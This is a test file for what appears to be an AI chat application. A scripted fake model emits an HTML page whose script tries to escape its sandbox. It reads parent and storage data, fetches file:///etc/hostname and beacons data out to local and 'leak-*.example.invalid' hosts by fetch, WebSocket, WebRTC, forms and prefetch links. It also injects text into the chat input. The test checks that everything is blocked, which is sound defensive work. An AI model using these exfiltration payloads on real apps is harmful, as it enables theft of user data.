import { createSocket } from 'node:dgram'
import { readFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { networkInterfaces, tmpdir } from 'node:os'
import path from 'node:path'
import { afterAll, beforeAll, expect, it } from 'vitest'
import { FakeModel } from './fake-model'
import { launch, newThread, send, startDisplay, stopDisplay, waitIdle } from './harness'

beforeAll(startDisplay)
afterAll(stopDisplay)

it('lets nothing out of a page that the agent wrote', async () => {
  const hits = new Set<string>(), http = createServer((q, r) => { hits.add(`http ${q.url}`); r.setHeader('access-control-allow-origin', '*'); r.end('x') }), udp = createSocket('udp4')
  http.on('connection', () => hits.add('tcp')); udp.on('message', () => hits.add('udp'))
  // A port that the search for model servers leaves out, since tests beside this one may be looking for some.
  await new Promise<void>((ok) => http.listen(5432, '0.0.0.0', ok)); await new Promise<void>((ok) => udp.bind(0, '0.0.0.0', ok))
  const ip = Object.values(networkInterfaces()).flat().find((n) => n!.family === 'IPv4' && !n!.internal)?.address ?? '127.0.0.1'
  const port = (http.address() as AddressInfo).port, url = `http://${ip}:${port}`
  const rtc = (name: string) => `{const c=new RTCPeerConnection({iceServers:[{urls:"stun:${ip}:${udp.address().port}"},{urls:"stun:leak-${name}.example.invalid"},{urls:"turn:${ip}:${port}?transport=tcp",username:"u",credential:"x"}]});c.createDataChannel("x");c.createOffer().then(o=>c.setLocalDescription(o))}`
  const hostile = `<b id=o></b><script>
const out={},T=async(n,f)=>{try{out[n]=await f()}catch(e){out[n]='blocked'}}, add=(t,p,to=document.head)=>{const e=Object.assign(document.createElement(t),p);to.append(e);return e};
(async()=>{
await T('parent',()=>parent.document.title); await T('storage',()=>localStorage.length); await T('bridge',()=>[typeof zeroth,typeof require,typeof process].join())
await T('popup',()=>String(window.open('about:blank','over-page')))
await T('fetch',()=>fetch('${url}/fetch').then(()=>'got through')); await T('file',()=>fetch('file:///etc/hostname').then(()=>'got through'))
new WebSocket('ws://${ip}:${port}/ws').onerror=()=>{}; navigator.sendBeacon('${url}/beacon','x'); new Image().src='${url}/img'
for(const r of ['dns-prefetch','preconnect','prefetch','modulepreload','stylesheet','icon']) add('link',{rel:r,href:'https://leak-'+r+'.example.invalid/'})
add('iframe',{src:'${url}/frame'},document.body); add('form',{action:'${url}/form'},document.body).submit()
add('script',{textContent:'${rtc('page')}'}); add('iframe',{srcdoc:'<script>${rtc('nested')}<'+'/script>'},document.body)
add('iframe',{srcdoc:'<script>location="https://leak-nested-visit.example.invalid"<'+'/script>'},document.body)
parent.postMessage({fill:'INJECTED'},'*')
o.textContent=JSON.stringify(out); setTimeout(()=>{location.href='${url}/visit?secret=1'},3500)
})()</script>`
  const model = new FakeModel(), log = path.join(tmpdir(), `hk-net-${process.pid}.json`)
  await model.start()
  const a = await launch(model.settings(), {}, undefined, [`--log-net-log=${log}`])
  try {
    model.script = ['```html view\n' + hostile + '\n```']
    await newThread(a.page); await send(a.page, 'Show it.'); await waitIdle(a.page)
    const said = await a.page.frameLocator('.page-frame').locator('#o').innerText()
    expect(JSON.parse(said)).toEqual({ parent: 'blocked', storage: 'blocked', bridge: 'undefined,undefined,undefined', popup: 'null', fetch: 'blocked', file: 'blocked' })
    await a.page.waitForTimeout(6000)
    expect(await a.page.getByRole('textbox', { name: 'Message' }).innerText()).not.toContain('INJECTED')
    expect([...hits]).toEqual([])
  } finally { await a.close(); model.stop(); http.close(); udp.close() }
  expect([...new Set(readFileSync(log, 'utf8').match(/leak-[a-z-]+/g) ?? [])]).toEqual([])
}, 60_000)
